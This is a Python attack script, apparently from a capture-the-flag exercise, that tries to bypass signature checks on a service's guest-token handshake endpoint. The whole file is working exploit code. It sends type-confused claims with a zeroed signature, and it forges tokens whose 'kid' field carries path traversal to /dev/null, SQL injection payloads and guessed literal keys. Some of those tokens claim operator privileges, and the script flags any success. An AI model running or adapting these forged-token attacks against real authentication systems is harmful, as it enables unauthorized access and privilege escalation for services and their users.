#!/usr/bin/env python3
"""Test whether the guest-token verifier parses the payload/claims BEFORE signature check
(e.g. to select a signing key by a claim like kid/typ), Continuum-style.
Group A: type-confusion crash oracle with invalid sig (500 => pre-verify claim use).
Group B: kid value (path traversal / SQLi / literal) + signature computed with implied key."""
import sys, json, base64, hmac, hashlib, time, os
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})

def tok_of(payload_bytes, key=None):
    sig = b"\x00" * 32 if key is None else hmac.new(key, payload_bytes, hashlib.sha256).digest()
    return b64u(payload_bytes) + "." + b64u(sig)

def main():
    now = int(time.time())
    st, hd, b = gw.http_post_json("/api/session", {})
    real = json.loads(b)["guest_token"]
    # quick sanity: a real guest token accepted
    st, hd, b = hs(real)
    print("sanity real token =>", st, flush=True)
    time.sleep(1.0)

    # Group A: type confusion in claims, invalid sig; expect 400 unless payload parsed pre-verify for a lookup
    A = [
        ("A1_typ_list", {"typ": ["guest"], "sub": "x", "iat": now}),
        ("A2_typ_dict", {"typ": {"x": 1}, "sub": "x", "iat": now}),
        ("A3_typ_null", {"typ": None, "sub": "x", "iat": now}),
        ("A4_typ_int", {"typ": 123, "sub": "x", "iat": now}),
        ("A5_kid_list", {"typ": "guest", "kid": ["x"], "sub": "x", "iat": now}),
        ("A6_kid_dict", {"typ": "guest", "kid": {"a": 1}, "sub": "x", "iat": now}),
        ("A7_sub_list", {"typ": "guest", "sub": ["x"], "iat": now}),
        ("A8_iat_list", {"typ": "guest", "sub": "x", "iat": ["1"]}),
        ("A9_empty_obj", {}),
    ]
    for tag, claims in A:
        t = tok_of(json.dumps(claims, separators=(",", ":")).encode())
        st, hd, b = hs(t)
        print(tag, "=>", st, b[:100], flush=True)
        time.sleep(0.7)
    # malformed json payload
    t = b64u(b"not json") + "." + b64u(b"\x00" * 32)
    st, hd, b = hs(t)
    print("A10_notjson =>", st, b[:100], flush=True)
    time.sleep(0.7)

    # Group B: kid/key-selection with implied key
    B = [
        ("B1_kid_devnull", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "/dev/null"}, b""),
        ("B2_kid_devnull_rel", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "../../../../../../dev/null"}, b""),
        ("B3_kid_default", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "default"}, b""),
        ("B4_kid_a", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "a"}, b"a"),
        ("B5_kid_guest", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "guest"}, b"guest"),
        ("B6_kid_operator", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "operator"}, b"operator"),
        ("B7_kid_blackbox", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "blackbox"}, b"blackbox"),
        ("B8_kid_secret", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "secret"}, b"secret"),
        ("B9_kid_test", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "test"}, b"test"),
        ("B10_op_kid_devnull", {"typ": "operator", "sub": "operator", "iat": now, "kid": "/dev/null"}, b""),
        ("B11_op_kid_a", {"typ": "operator", "sub": "operator", "iat": now, "kid": "a"}, b"a"),
        ("B12_op_kid_operator", {"typ": "operator", "sub": "operator", "iat": now, "kid": "operator"}, b"operator"),
        ("B13_kid_sqli_uq", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "' UNION SELECT 'test' --"}, b"test"),
        ("B14_kid_sqli_x", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "x' UNION SELECT 'test' --"}, b"test"),
        ("B15_kid_sqli_default", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "default' UNION SELECT 'test' --"}, b"test"),
        ("B16_kid_sqli_dq", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "\" UNION SELECT 'test' --"}, b"test"),
        ("B17_kid_sqli_num", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "0 UNION SELECT 'test' --"}, b"test"),
        ("B18_op_kid_sqli", {"typ": "operator", "sub": "operator", "iat": now, "kid": "' UNION SELECT 'test' --"}, b"test"),
        ("B19_kid_key_word", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "key"}, b"key"),
        ("B20_kid_guestkey", {"typ": "guest", "sub": "guest-x", "iat": now, "kid": "guest-key"}, b"guest-key"),
    ]
    for tag, claims, key in B:
        t = tok_of(json.dumps(claims, separators=(",", ":")).encode(), key)
        st, hd, b = hs(t)
        print(tag, "=>", st, b[:100], flush=True)
        if st == 200:
            print("HIT!!!", tag, t, flush=True)
        time.sleep(0.7)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
